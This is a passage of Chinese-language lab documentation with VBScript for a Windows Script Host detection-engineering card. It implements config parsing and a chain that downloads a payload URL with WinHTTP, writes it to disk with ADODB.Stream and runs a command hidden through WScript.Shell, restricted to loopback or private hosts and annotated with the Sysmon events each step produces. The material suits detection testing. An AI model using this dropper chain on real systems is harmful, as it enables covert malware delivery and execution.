本段实现 `SkipWs`、`IsHex4`、`ParseJsonString`、`ParseJsonScalar` 与 `ParseJsonObject`，只接受 RFC 8259 的扁平 JSON 对象（值是字符串、数字、`true`/`false`/`null`），拒绝 BOM、重复键、尾随逗号、嵌套对象与数组、未转义控制字符与非法 `\uXXXX`。本卡配置字段全为字符串，故嵌套结构直接按 `E_JSON`（退出码 3）拒绝，避免引入不必要的解析复杂度；数值标量交由字段类型校验以 `E_VERIFY` 拒绝。

```vb
' 脚本宿主COM加载.wsf 第 4/11 段：严格扁平 JSON 对象解析器
' SkipWs：跳过 RFC 8259 允许的四种空白（空格、TAB、CR、LF），返回新位置。
Function SkipWs(ByVal text, ByVal i, ByVal n)
    Do While i <= n
        If InStr(1, " " & vbTab & vbCr & vbLf, Mid(text, i, 1), vbBinaryCompare) = 0 Then Exit Do
        i = i + 1
    Loop
    SkipWs = i
End Function

' IsHex4：校验 4 字符 \u 转义是否为十六进制数字，输入长度须为 4。
Function IsHex4(ByVal s)
    Dim k, ch
    IsHex4 = True
    For k = 1 To 4
        ch = Mid(s, k, 1)
        If InStr(1, "0123456789abcdefABCDEF", ch, vbBinaryCompare) = 0 Then
            IsHex4 = False
            Exit Function
        End If
    Next
End Function

' ParseJsonString：从索引 i 处的双引号开始解析字符串，返回解码文本并回写结束后的索引 i。
' 失败分支：未转义 C0 控制字符、非法转义、\u 非十六进制或字符串未闭合均抛 E_JSON(3)。
Function ParseJsonString(ByVal text, ByRef i, ByVal n)
    Dim out, ch, c, code, hexPart
    i = i + 1
    out = ""
    Do While i <= n
        ch = Mid(text, i, 1)
        If ch = """" Then
            i = i + 1
            ParseJsonString = out
            Exit Function
        End If
        c = AscW(ch)
        ' AscW 对高码位返回负数，故仅把 0..31 判为非法未转义控制字符
        If c >= 0 And c < 32 Then RaiseCard 3, "E_JSON", "unescaped control char in string"
        If ch = "\" Then
            i = i + 1
            If i > n Then RaiseCard 3, "E_JSON", "dangling backslash"
            ch = Mid(text, i, 1)
            Select Case ch
                Case """" , "\" , "/" : out = out & ch
                Case "b" : out = out & ChrW(8)
                Case "f" : out = out & ChrW(12)
                Case "n" : out = out & ChrW(10)
                Case "r" : out = out & ChrW(13)
                Case "t" : out = out & ChrW(9)
                Case "u"
                    hexPart = Mid(text, i + 1, 4)
                    If Len(hexPart) < 4 Or Not IsHex4(hexPart) Then RaiseCard 3, "E_JSON", "bad unicode escape"
                    code = CLng("&H" & hexPart)
                    out = out & ChrW(code)
                    i = i + 4
                Case Else
                    RaiseCard 3, "E_JSON", "invalid escape sequence"
            End Select
        Else
            out = out & ch
        End If
        i = i + 1
    Loop
    RaiseCard 3, "E_JSON", "unterminated string"
End Function

' ParseJsonScalar：解析字符串或标量字面量并回写结束索引；对象/数组/未知 token 抛 E_JSON(3)。
Function ParseJsonScalar(ByVal text, ByRef i, ByVal n)
    Dim ch, lit
    If Mid(text, i, 1) = """" Then
        ParseJsonScalar = ParseJsonString(text, i, n)
        Exit Function
    End If
    ' 字面量逐字匹配，防止把 trueX 误判为 true；NaN/Infinity 无合法起始，落到 E_JSON
    If Mid(text, i, 4) = "true" Then
        i = i + 4
        ParseJsonScalar = "true"
        Exit Function
    ElseIf Mid(text, i, 5) = "false" Then
        i = i + 5
        ParseJsonScalar = "false"
        Exit Function
    ElseIf Mid(text, i, 4) = "null" Then
        i = i + 4
        ParseJsonScalar = "null"
        Exit Function
    End If
    ' 数字只收集 RFC 8259 数字字符；本卡所有配置字段要求字符串，最终由类型校验拒绝
    lit = ""
    Do While i <= n
        ch = Mid(text, i, 1)
        If InStr(1, "0123456789+-.eE", ch, vbBinaryCompare) = 0 Then Exit Do
        lit = lit & ch
        i = i + 1
    Loop
    If Len(lit) = 0 Then RaiseCard 3, "E_JSON", "unsupported JSON value"
    ParseJsonScalar = lit
End Function

' ParseJsonObject：把扁平 JSON 对象解析为 Scripting.Dictionary（键→字符串值）。
' 输入为去 BOM 后的 UTF-8 文本；任何语法或重复键错误抛 E_JSON(3)，不返回部分结果。
Function ParseJsonObject(ByVal text)
    Dim d, i, n, key, val
    Set d = CreateObject("Scripting.Dictionary")
    n = Len(text)
    i = SkipWs(text, 1, n)
    If i > n Or Mid(text, i, 1) <> "{" Then RaiseCard 3, "E_JSON", "top-level must be object"
    i = SkipWs(text, i + 1, n)
    If i <= n And Mid(text, i, 1) = "}" Then
        Set ParseJsonObject = d
        Exit Function
    End If
    Do
        i = SkipWs(text, i, n)
        If i > n Or Mid(text, i, 1) <> """" Then RaiseCard 3, "E_JSON", "expected string key"
        key = ParseJsonString(text, i, n)
        If d.Exists(key) Then RaiseCard 3, "E_JSON", "duplicate key rejected"
        i = SkipWs(text, i, n)
        If i > n Or Mid(text, i, 1) <> ":" Then RaiseCard 3, "E_JSON", "expected colon"
        i = SkipWs(text, i + 1, n)
        val = ParseJsonScalar(text, i, n)
        d.Add key, val
        i = SkipWs(text, i, n)
        If i > n Then RaiseCard 3, "E_JSON", "unterminated object"
        If Mid(text, i, 1) = "}" Then Exit Do
        If Mid(text, i, 1) <> "," Then RaiseCard 3, "E_JSON", "expected comma or brace"
        i = SkipWs(text, i + 1, n)
        If i <= n And Mid(text, i, 1) = "}" Then RaiseCard 3, "E_JSON", "trailing comma rejected"
    Loop
    If SkipWs(text, i + 1, n) <= n Then RaiseCard 3, "E_JSON", "trailing content after object"
    Set ParseJsonObject = d
End Function
```

条件：见卡头前提；本段只解析本卡所需的扁平对象，若靶场配置写入数组或嵌套对象会被 `E_JSON` 拒绝，属预期行为。
检测/噪声：纯内存解析，无独立系统行为，随主流程（配置加载）触发；解析失败只产生 `fatal` 日志，不写 `<OUT_FILE>`、不发起连接。

### 5. UTF-8 严格读取、URL 与配置取值约束

本段实现 `ReadUtf8Text`（用 `ADODB.Stream` 读字节、拒绝 BOM，并以 UTF-8 文本往返编码逐字节比对来拒绝非法 UTF-8）、`ReadConfigFile`、`UrlInfo` 与 `ValidateConfig`。`<PAYLOAD_URL>` 仅允许 `http://`/`https://` 与回环或 RFC 1918 私网主机，拒绝 userinfo、查询串与片段，避免误连真实资产，同时拆出 `remote_addr` 供日志与 Sysmon 3/22 对照。

```vb
' 脚本宿主COM加载.wsf 第 5/11 段：UTF-8 严格读取、URL 与配置取值约束
' ReadUtf8Text：读取 ≤1 MiB 的 UTF-8 无 BOM 配置文本；非法字节、BOM 或空文件抛 E_JSON(3)。
' 输入 path 为绝对路径；输出 VBScript 字符串（UTF-16）；读取被拒由调用方归 E_PERM(4)。
Function ReadUtf8Text(ByVal path)
    Dim stBin, stText, stCheck, raw, txt, sz, bom, skip
    Set stBin = CreateObject("ADODB.Stream")
    stBin.Type = 1
    stBin.Open
    stBin.LoadFromFile path
    sz = stBin.Size
    If sz = 0 Then RaiseCard 3, "E_JSON", "empty config file"
    If sz > MAX_CFG_BYTES Then RaiseCard 3, "E_JSON", "config exceeds 1 MiB"
    raw = stBin.Read(sz)
    stBin.Close
    ' EF BB BF 为 UTF-8 BOM，RFC 8259 与 D02 均不允许
    If sz >= 3 Then
        If AscB(MidB(raw, 1, 1)) = 239 And AscB(MidB(raw, 2, 1)) = 187 And AscB(MidB(raw, 3, 1)) = 191 Then
            RaiseCard 3, "E_JSON", "UTF-8 BOM rejected"
        End If
    End If
    Set stText = CreateObject("ADODB.Stream")
    stText.Type = 2
    stText.Charset = "utf-8"
    stText.Open
    stText.LoadFromFile path
    txt = stText.ReadText(-1)
    stText.Close
    ' 往返校验：非法 UTF-8 字节被解码成 U+FFFD，重新编码后与原字节不一致即拒绝
    Set stCheck = CreateObject("ADODB.Stream")
    stCheck.Type = 2
    stCheck.Charset = "utf-8"
    stCheck.Open
    stCheck.WriteText txt
    stCheck.Position = 0
    Set stBin = CreateObject("ADODB.Stream")
    stBin.Type = 1
    stBin.Open
    stCheck.CopyTo stBin
    ' 文本流以 UTF-8 重新编码时可能前置 BOM，先按字节识别并跳过再比对
    skip = 0
    If stBin.Size >= 3 Then
        bom = stBin.Read(3)
        If AscB(MidB(bom, 1, 1)) = 239 And AscB(MidB(bom, 2, 1)) = 187 And AscB(MidB(bom, 3, 1)) = 191 Then
            skip = 3
        Else
            stBin.Position = 0
        End If
    End If
    If stBin.Size - skip <> sz Then RaiseCard 3, "E_JSON", "invalid UTF-8 byte sequence"
    If StrComp(stBin.Read(sz), raw, vbBinaryCompare) <> 0 Then RaiseCard 3, "E_JSON", "invalid UTF-8 byte sequence"
    stBin.Close
    stCheck.Close
    ReadUtf8Text = txt
End Function

' ReadConfigFile：按 explicit 决定文件缺失是 E_ARG(1) 还是跳过；输出 jsonText 与 loaded 标记。
Sub ReadConfigFile(ByVal path, ByVal explicit, ByRef jsonText, ByRef loaded)
    Dim fso, eCode
    On Error Resume Next
    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FileExists(path) Then
        eCode = ErrHex(Err.Number)
        On Error GoTo 0
        If explicit Then RaiseCard 1, "E_ARG", "explicit config not found"
        loaded = False
        jsonText = ""
        Exit Sub
    End If
    eCode = ErrHex(Err.Number)
    On Error GoTo 0
    If eCode = "80070005" Then RaiseCard 4, "E_PERM", "config access denied"
    jsonText = ReadUtf8Text(path)
    loaded = True
End Sub

' UrlInfo：校验并拆解 <PAYLOAD_URL>，输出 ByRef host、port、remoteAddr。
' 仅允许 http/https + 回环/私网主机，拒绝 userinfo、查询串、片段与非数字端口，失败抛 E_ARG(1)。
Sub UrlInfo(ByVal url, ByRef host, ByRef port, ByRef remoteAddr)
    Dim rest, scheme, hostPort, slashPos, colonPos, p, hostLow
    If Len(url) > MAX_URL_LEN Then RaiseCard 1, "E_ARG", "payload_url too long"
    If InStr(1, url, "@", vbBinaryCompare) > 0 Then RaiseCard 1, "E_ARG", "userinfo forbidden in payload_url"
    If InStr(1, url, "?", vbBinaryCompare) > 0 Or InStr(1, url, "#", vbBinaryCompare) > 0 Then
        RaiseCard 1, "E_ARG", "query/fragment forbidden in payload_url"
    End If
    scheme = LCase(Left(url, 7))
    If scheme = "http://" Then
        rest = Mid(url, 8)
        port = "80"
    ElseIf LCase(Left(url, 8)) = "https://" Then
        rest = Mid(url, 9)
        port = "443"
    Else
        RaiseCard 1, "E_ARG", "payload_url scheme must be http or https"
    End If
    slashPos = InStr(1, rest, "/", vbBinaryCompare)
    If slashPos > 0 Then
        hostPort = Left(rest, slashPos - 1)
    Else
        hostPort = rest
    End If
    If Len(hostPort) = 0 Then RaiseCard 1, "E_ARG", "payload_url missing host"
    colonPos = InStrRev(hostPort, ":")
    If colonPos > 0 Then
        host = Left(hostPort, colonPos - 1)
        p = Mid(hostPort, colonPos + 1)
        If Len(p) = 0 Or Not IsNumeric(p) Then RaiseCard 1, "E_ARG", "invalid port in payload_url"
        If CLng(p) < 1 Or CLng(p) > 65535 Then RaiseCard 1, "E_ARG", "port out of range"
        port = CStr(CLng(p))
    Else
        host = hostPort
    End If
    hostLow = LCase(host)
    ' 仅允许回环、localhost 与 RFC 1918 私网，禁止指向公网真实资产
    If hostLow <> "127.0.0.1" And hostLow <> "localhost" Then
        If Left(hostLow, 4) <> "10." And Left(hostLow, 8) <> "192.168." Then
            If Not (Left(hostLow, 6) = "172.16" Or Left(hostLow, 6) = "172.17" Or _
                    Left(hostLow, 6) = "172.18" Or Left(hostLow, 6) = "172.19" Or _
                    Left(hostLow, 6) = "172.20" Or Left(hostLow, 6) = "172.21" Or _
                    Left(hostLow, 6) = "172.22" Or Left(hostLow, 6) = "172.23" Or _
                    Left(hostLow, 6) = "172.24" Or Left(hostLow, 6) = "172.25" Or _
                    Left(hostLow, 6) = "172.26" Or Left(hostLow, 6) = "172.27" Or _
                    Left(hostLow, 6) = "172.28" Or Left(hostLow, 6) = "172.29" Or _
                    Left(hostLow, 6) = "172.30" Or Left(hostLow, 6) = "172.31") Then
                RaiseCard 1, "E_ARG", "payload_url host must be loopback or RFC1918"
            End If
        End If
    End If
    remoteAddr = host & ":" & port
End Sub

' ValidateConfig：对合并后的全部字段做长度、字符集与安全边界校验；失败按 E_ARG(1) 抛出。
Sub ValidateConfig(ByVal cfg)
    Dim host, port, remoteAddr
    If Len(cfg.Item("script_file")) = 0 Or Len(cfg.Item("script_file")) > MAX_PATH_LEN Then RaiseCard 1, "E_ARG", "invalid script_file"
    If Len(cfg.Item("log_file")) = 0 Or Len(cfg.Item("log_file")) > MAX_PATH_LEN Then RaiseCard 1, "E_ARG", "invalid log_file"
    If Len(cfg.Item("out_file")) = 0 Or Len(cfg.Item("out_file")) > MAX_PATH_LEN Then RaiseCard 1, "E_ARG", "invalid out_file"
    ' 路径禁止 .. 段与换行，避免越出当前工作目录或注入日志行
    If InStr(1, cfg.Item("out_file"), "..", vbBinaryCompare) > 0 Then RaiseCard 1, "E_ARG", "out_file must not contain .."
    If InStr(1, cfg.Item("log_file"), "..", vbBinaryCompare) > 0 Then RaiseCard 1, "E_ARG", "log_file must not contain .."
    If InStr(1, cfg.Item("command"), vbCr, vbBinaryCompare) > 0 Or InStr(1, cfg.Item("command"), vbLf, vbBinaryCompare) > 0 Then
        RaiseCard 1, "E_ARG", "command must be single line"
    End If
    If Len(cfg.Item("command")) = 0 Or Len(cfg.Item("command")) > MAX_CMD_LEN Then RaiseCard 1, "E_ARG", "invalid command"
    If LevelOf(cfg.Item("log_level")) < 0 Then RaiseCard 1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR"
    UrlInfo cfg.Item("payload_url"), host, port, remoteAddr
    cfg.Add "remote_addr", remoteAddr
End Sub
```

条件：见卡头前提；`<CONFIG_FILE>` 只读取不修改，`ReadUtf8Text` 仅用 `ADODB.Stream` 读字节不写 `<OUT_FILE>`；`<PAYLOAD_URL>` 指向公网或非允许端口时按 `E_ARG` 拒绝。
检测/噪声：读取配置文件产生文件访问审计；`ReadUtf8Text` 实例化 `ADODB.Stream` 读取文件，不产生 `<OUT_FILE>` 写入或网络出站；校验失败只产生 `fatal` 日志。

### 6. 四层合并与配置加载

本段实现 `MergeField`、`PickCli` 与 `LoadConfig`，按命令行 > `CSKF_*` 环境变量 > JSON 字段 > 源文件 `Const` 默认宏合并全部字段。合并完成后先切换 `g_logFile`/`g_logLevel` 再输出 `config.default_missing`、`config.unknown_field` 与 `config.loaded`，避免日志落到错误的默认路径；`g_engine`/`g_mode` 由 `ParseArgs` 预先写入。

```vb
' 脚本宿主COM加载.wsf 第 6/11 段：四层合并与配置加载
' MergeField：按命令行 > CSKF_* 环境变量 > JSON 字段 > Const 默认宏合并单字段。
' JSON 层字段类型非字符串抛 E_VERIFY(3)；输出合并后的字符串值。
Function MergeField(ByVal name, ByVal cliVal, ByVal envName, ByVal jsonObj, ByVal defaultVal)
    Dim sh, envVal, v
    If Len(cliVal) > 0 Then
        MergeField = cliVal
        Exit Function
    End If
    Set sh = CreateObject("WScript.Shell")
    envVal = sh.Environment("PROCESS")(envName)
    Set sh = Nothing
    If Len(envVal) > 0 Then
        MergeField = envVal
        Exit Function
    End If
    If jsonObj.Exists(name) Then
        v = jsonObj.Item(name)
        If VarType(v) <> vbString Then RaiseCard 3, "E_VERIFY", "config field must be string: " & name
        MergeField = v
        Exit Function
    End If
    MergeField = defaultVal
End Function

' PickCli：大小写不敏感读取命名命令行参数，缺失时返回空串供 MergeField 继续回退。
Function PickCli(ByVal cli, ByVal name)
    Dim k
    PickCli = ""
    For Each k In cli.Named
        If LCase(CStr(k)) = LCase(name) Then
            PickCli = cli.Named(CStr(k))
            Exit Function
        End If
    Next
End Function

' LoadConfig：执行四层合并与校验，设置 g_logLevel，并输出 config.loaded 与未知字段 WARN。
Sub LoadConfig(ByVal cli)
    Dim cfgPath, explicit, jsonText, loaded, jsonObj, k, cfg, sh
    cfgPath = PickCli(cli, "config")
    explicit = (Len(cfgPath) > 0)
    If Not explicit Then
        Set sh = CreateObject("WScript.Shell")
        cfgPath = sh.Environment("PROCESS")("CSKF_CONFIG")
        Set sh = Nothing
        explicit = (Len(cfgPath) > 0)
    End If
    If Len(cfgPath) = 0 Then cfgPath = CSKF_CONFIG_DEFAULT
    Set cfg = CreateObject("Scripting.Dictionary")
    ReadConfigFile cfgPath, explicit, jsonText, loaded
    Set jsonObj = CreateObject("Scripting.Dictionary")
    If loaded Then Set jsonObj = ParseJsonObject(jsonText)
    cfg.Add "script_file", MergeField("script_file", PickCli(cli, "script"), "CSKF_SCRIPT_FILE", jsonObj, CSKF_SCRIPT_FILE_DEFAULT)
    cfg.Add "payload_url", MergeField("payload_url", PickCli(cli, "payload-url"), "CSKF_PAYLOAD_URL", jsonObj, CSKF_PAYLOAD_URL_DEFAULT)
    cfg.Add "out_file", MergeField("out_file", PickCli(cli, "out-file"), "CSKF_OUT_FILE", jsonObj, CSKF_OUT_FILE_DEFAULT)
    cfg.Add "command", MergeField("command", PickCli(cli, "command"), "CSKF_COMMAND", jsonObj, CSKF_COMMAND_DEFAULT)
    cfg.Add "log_file", MergeField("log_file", PickCli(cli, "log-file"), "CSKF_LOG_FILE", jsonObj, CSKF_LOG_FILE_DEFAULT)
    cfg.Add "log_level", MergeField("log_level", PickCli(cli, "log-level"), "CSKF_LOG_LEVEL", jsonObj, CSKF_LOG_LEVEL_DEFAULT)
    ValidateConfig cfg
    ' 先切换日志落点与级别，再输出后续 WARN/INFO，确保读到合并后的 log_file
    g_logFile = cfg.Item("log_file")
    g_logLevel = LevelOf(cfg.Item("log_level"))
    Set g_cfg = cfg
    If Not loaded Then EmitLog "WARN", "config.default_missing", 1, "default config missing; defaults used", "", -1, "", -1
    If loaded Then
        For Each k In jsonObj.Keys
            If Not cfg.Exists(k) Then EmitLog "WARN", "config.unknown_field", 0, "unknown field ignored: " & CStr(k), "", -1, "", -1
        Next
    End If
    EmitLog "INFO", "config.loaded", 0, "config loaded: engine=" & g_engine & _
            " mode=" & g_mode & " log_level=" & cfg.Item("log_level") & _
            " json_loaded=" & CStr(loaded), "", -1, "", -1
End Sub
```

条件：见卡头前提；`LoadConfig` 调用前须先由 `ParseArgs` 设置 `g_engine` 与 `g_mode`，并在合并完成后、输出 `config.loaded` 前切换 `g_logFile` 与 `g_logLevel`。
检测/噪声：读取配置与 `CSKF_*` 环境变量触发文件访问与 COM 初始化；`config.loaded` 不含配置原文，`config.unknown_field` 只记字段名；本段本身不联网、不写 `<OUT_FILE>`。

### 7. WinHTTP 同步下载与本地测试字节

本段实现 `HttpDownload` 与 `LocalTestBytes`。`HttpDownload` 按清单行顺序调用 `CreateObject("WinHttp.WinHttpRequest.5.1")` → `Open "GET", "<PAYLOAD_URL>", False` → `Send` → `ResponseBody`，把 `VT_ARRAY|VT_UI1` 字节数组原样交给调用方传入 `ADODB.Stream.Write`；连接失败、超时、非 200 与超限分别映射到 D02 的 `E_NET`/`E_TIMEOUT`/`E_VERIFY`/`E_FRAME`。`LocalTestBytes` 仅在 `--mode local` 下生成 64 字节确定性测试模式，替代网络下载以便无测试服务时验证写盘链。

```vb
' 脚本宿主COM加载.wsf 第 7/11 段：WinHTTP 同步下载与本地测试字节
' HttpDownload：同步 GET 拉取 <PAYLOAD_URL>；输出字节数组 bytes、HTTP 状态 status、remoteAddr 与耗时 durationMs。
' 失败分支：0x800A01AD→E_PERM(4)；0x80072EE2→E_TIMEOUT(2)；其他 WinHTTP 错误→E_NET(2)；
'           非 200→E_VERIFY(3)；空响应→E_NET(2)；超 1 MiB→E_FRAME(3)。
Sub HttpDownload(ByVal url, ByRef bytes, ByRef status, ByRef remoteAddr, ByRef durationMs)
    Dim req, t0, errCode, sz
    t0 = Timer()
    On Error Resume Next
    Set req = CreateObject("WinHttp.WinHttpRequest.5.1")
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    ' 0x800A01AD 与清单行失败分支一致：组件被禁用、未注册或 64/32 位不匹配
    If errCode = "800A01AD" Then RaiseCard 4, "E_PERM", "WinHTTP COM unavailable (0x800A01AD)"
    If errCode <> "00000000" Then RaiseCard 2, "E_NET", "WinHTTP create failed:0x" & errCode
    ' SetTimeouts 四项依次为解析、连接、发送、接收超时（毫秒），防止靶场无监听时长久挂起
    req.SetTimeouts 10000, 10000, 10000, 10000
    On Error Resume Next
    ' 第三参数 False 表示同步；Send 阻塞直到收到响应或超时
    req.Open "GET", url, False
    If Err.Number = 0 Then req.Send
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    If errCode = "80072EE2" Then RaiseCard 2, "E_TIMEOUT", "WinHTTP timeout:0x80072EE2"
    If errCode <> "00000000" Then RaiseCard 2, "E_NET", "WinHTTP failed:0x" & errCode
    status = req.Status
    If status <> 200 Then RaiseCard 3, "E_VERIFY", "HTTP status not 200:" & CStr(status)
    ' ResponseBody 直接是 VT_ARRAY|VT_UI1，可原样传给 ADODB.Stream.Write
    bytes = req.ResponseBody
    If IsEmpty(bytes) Then RaiseCard 2, "E_NET", "empty ResponseBody"
    sz = UBound(bytes) + 1
    If sz < 1 Then RaiseCard 2, "E_NET", "empty ResponseBody"
    If sz > MAX_RESP_BYTES Then RaiseCard 3, "E_FRAME", "response exceeds 1 MiB"
    remoteAddr = g_cfg.Item("remote_addr")
    durationMs = CLng((Timer() - t0) * 1000)
    If durationMs < 0 Then durationMs = 0
    Set req = Nothing
End Sub

' LocalTestBytes：生成 64 字节确定性测试模式，供 --mode local 在无测试服务时验证写盘链。
' 无输入；输出 ByRef bytes 为 VT_ARRAY|VT_UI1；非真实载荷、不含可执行代码。
Sub LocalTestBytes(ByRef bytes)
    Dim k
    ReDim bytes(63)
    ' 线性递增字节模式便于在十六进制查看器中核对落盘内容
    For k = 0 To 63
        bytes(k) = (k * 7 + 65) Mod 256
    Next
End Sub
```

条件：见卡头前提；`<PAYLOAD_URL>` 须指向本地或隔离网段自建测试服务并返回 200 与 ≤1 MiB 响应体；`--mode local` 不发起任何网络连接。
检测/噪声：正式下载产生 `WinHttpRequest` COM 加载、到 `127.0.0.1:<端口>` 的 TCP 连接（Sysmon 3 出站、若经过代理或网关还有代理日志；使用域名时另有 Sysmon 22 DNS 查询），脚本侧记 `http.get`（含 `remote_addr`、`bytes`、`duration_ms`）；`LocalTestBytes` 无网络行为。

### 8. ADODB.Stream 二进制写盘与位数回退提示

本段实现 `BitnessHint`、`StreamWriteBinary` 与 `ProbeComAvailability`。`StreamWriteBinary` 严格按清单行顺序执行 `CreateObject("ADODB.Stream")` → `st.Type = 1` → `st.Open` → `st.Write <BYTES>` → `st.SaveToFile "<OUT_FILE>", 2` → `st.Close`；`0x800A01AD` 或写盘被拒统一归 `E_PERM`（退出码 4），并在 64 位宿主上附加 `SysWOW64\cscript.exe` 回退提示。`ProbeComAvailability` 供 `--selftest` 只读探测组件可用性，不写文件、不联网。

```vb
' 脚本宿主COM加载.wsf 第 8/11 段：ADODB.Stream 二进制写盘与位数回退提示
' BitnessHint：检测当前宿主是否为 64 位；输出追加的回退提示或空串，供 0x800A01AD 失败分支使用。
Function BitnessHint()
    Dim sh, arch, wow64, hint
    Set sh = CreateObject("WScript.Shell")
    arch = UCase(sh.ExpandEnvironmentStrings("%PROCESSOR_ARCHITECTURE%"))
    wow64 = sh.ExpandEnvironmentStrings("%PROCESSOR_ARCHITEW6432%")
    Set sh = Nothing
    hint = ""
    ' 64 位宿主无法加载仅注册于 32 位注册表视图的 COM 组件，改用 SysWOW64 下的 32 位 cscript.exe
    If arch = "AMD64" Or arch = "IA64" Or Len(wow64) > 0 Then
        hint = "; try SysWOW64\cscript.exe (32-bit host)"
    End If
    BitnessHint = hint
End Function

' StreamWriteBinary：按 adTypeBinary(1) 写入 <OUT_FILE> 并返回写入字节数。
' 输入 path 为已校验输出路径，bytes 为 VT_ARRAY|VT_UI1；失败抛 E_PERM(4)（含 0x800A01AD 提示）。
Function StreamWriteBinary(ByVal path, ByRef bytes)
    Dim st, errCode, sz
    sz = UBound(bytes) + 1
    If Not EnsureParentDir(path) Then RaiseCard 4, "E_PERM", "cannot create output parent dir"
    On Error Resume Next
    Set st = CreateObject("ADODB.Stream")
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    If errCode = "800A01AD" Then RaiseCard 4, "E_PERM", "ADODB.Stream disabled:0x800A01AD" & BitnessHint()
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "ADODB.Stream create failed:0x" & errCode
    On Error Resume Next
    ' Type=1 (adTypeBinary) 必须在 Open 之前设置，才能把 ResponseBody 字节数组直接传给 Write
    st.Type = 1
    st.Open
    st.Write bytes
    ' 2 = adSaveCreateOverWrite：覆盖已有 <OUT_FILE> 或创建新文件
    st.SaveToFile path, 2
    errCode = ErrHex(Err.Number)
    If errCode = "00000000" Then st.Close
    Set st = Nothing
    On Error GoTo 0
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "ADODB.Stream save failed:0x" & errCode
    StreamWriteBinary = sz
End Function

' ProbeComAvailability：只读实例化 WScript.Shell、ADODB.Stream、WinHTTP 与 JScript 侧 COM。
' 输入无；输出单行 ASCII 摘要或 "COMUnavailable:0x........"；不写文件、不联网、不启动子进程。
Function ProbeComAvailability()
    Dim sh, st, req, out
    On Error Resume Next
    Set sh = CreateObject("WScript.Shell")
    Set st = CreateObject("ADODB.Stream")
    If Err.Number = 0 Then st.Close
    Set req = CreateObject("WinHttp.WinHttpRequest.5.1")
    If Err.Number <> 0 Then
        out = "COMUnavailable:0x" & ErrHex(Err.Number) & BitnessHint()
        On Error GoTo 0
        ProbeComAvailability = out
        Exit Function
    End If
    Set sh = Nothing
    Set st = Nothing
    Set req = Nothing
    ' 跨引擎调用 JScript 侧只读探测，确认 new ActiveXObject 形态可用
    out = CSKF_JsProbe()
    On Error GoTo 0
    ProbeComAvailability = "WScript.Shell=ok;ADODB.Stream=ok;WinHTTP=ok;js=" & out
End Function
```

条件：见卡头前提；`<OUT_FILE>` 所在父目录须可写，且 `ADODB.Stream` 未被组策略或注销操作禁用；`ProbeComAvailability` 仅构造对象并立即 `Close`，不调用 `Open`/`SaveToFile`。
检测/噪声：`StreamWriteBinary` 的 `SaveToFile` 直接产生 Sysmon 11（`FileCreate`/`FileCreateStreamHash` 视配置）与文件覆盖审计，可与同进程 `cscript.exe`/`wscript.exe` 命令行关联；`0x800A01AD` 失败时无文件落盘但仍有 COM 激活失败线索（如 DCOM/COM 相关 ETW）；`ProbeComAvailability` 无独立写盘行为。

### 9. WScript.Shell 隐藏执行与 JScript 交叉引擎链

本段实现 `ShellRunCommand`、`RunJsChain` 与 `Usage`。VBScript 主链用 `sh.Run "<COMMAND>", 0, False` 隐藏异步提交测试命令，并明确异步返回值不代表子进程退出码；`RunJsChain` 调用第 1 段的 JScript 函数，覆盖 `new ActiveXObject("WScript.Shell")` 与 `WScript.CreateObject("ADODB.Stream")` 两条等价加载路径，全部跨引擎参数与返回值只使用标量。

```vb
' 脚本宿主COM加载.wsf 第 9/11 段：WScript.Shell 隐藏执行与 JScript 交叉引擎链
' ShellRunCommand：调用 WScript.Shell.Run "<COMMAND>", 0, False 隐藏异步提交测试命令。
' 输入 command 为已校验的无害单行命令；返回 Run 的立即返回值（异步时为 0，不是子进程退出码）。
Function ShellRunCommand(ByVal command)
    Dim sh, rc, errCode
    On Error Resume Next
    Set sh = CreateObject("WScript.Shell")
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    If errCode = "800A01AD" Then RaiseCard 4, "E_PERM", "WScript.Shell disabled:0x800A01AD" & BitnessHint()
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "WScript.Shell create failed:0x" & errCode
    On Error Resume Next
    ' 0=隐藏窗口，False=不等待返回；子进程在 Sysmon 1 中以 ParentImage=cscript.exe/wscript.exe 出现
    rc = sh.Run(command, 0, False)
    errCode = ErrHex(Err.Number)
    Set sh = Nothing
    On Error GoTo 0
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "WScript.Shell.Run failed:0x" & errCode
    ShellRunCommand = rc
End Function

' RunJsChain：调用同 job JScript 块的等价 COM 链，输出 written 为写盘字节数。
' 输入 path/<OUT_FILE>、text（ASCII 测试文本）、command；失败按 E_PERM(4) 抛出。
Sub RunJsChain(ByVal path, ByVal text, ByVal command, ByRef written)
    Dim errCode
    On Error Resume Next
    ' 只传标量路径与文本；JScript 侧以 Type=2 文本模式写 ASCII 摘要，不跨引擎传 SAFEARRAY
    written = CSKF_JsStreamWrite(path, text)
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    If errCode = "800A01AD" Then RaiseCard 4, "E_PERM", "JScript ActiveX disabled:0x800A01AD" & BitnessHint()
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "JScript stream save failed:0x" & errCode
    On Error Resume Next
    ' JScript 侧 new ActiveXObject("WScript.Shell").Run(command, 0, false) 隐藏异步提交
    CSKF_JsShellRun command
    errCode = ErrHex(Err.Number)
    On Error GoTo 0
    If errCode <> "00000000" Then RaiseCard 4, "E_PERM", "JScript shell run failed:0x" & errCode
End Sub

' Usage：打印本卡命令行用法与隔离靶场示例，仅文本输出，不改变系统状态。
Sub Usage()
    WScript.Echo "CSKF R-C2X-174: WSH VBScript/JScript COM chain lab (loopback only)"
    WScript.Echo "  cscript.exe //nologo //B <SCRIPT_FILE> [--config <CONFIG_FILE>] [--log-level INFO]"
    WScript.Echo "  wscript.exe //B <SCRIPT_FILE> --selftest"
    WScript.Echo "  options: --engine vbscript|jscript --mode chain|local --payload-url URL"
    WScript.Echo "           --out-file PATH --command CMD --script PATH --log-file PATH --selftest --help"
    WScript.Echo "  //E:vbscript / //E:jscript force engine for single-language scripts; .wsf uses <script language>."
End Sub
```

条件：见卡头前提；`--command` 仅填无害本地测试命令；跨引擎标量调用依赖同一 `.wsf` `<job>` 同时加载 JScript 与 VBScript 两个脚本块。
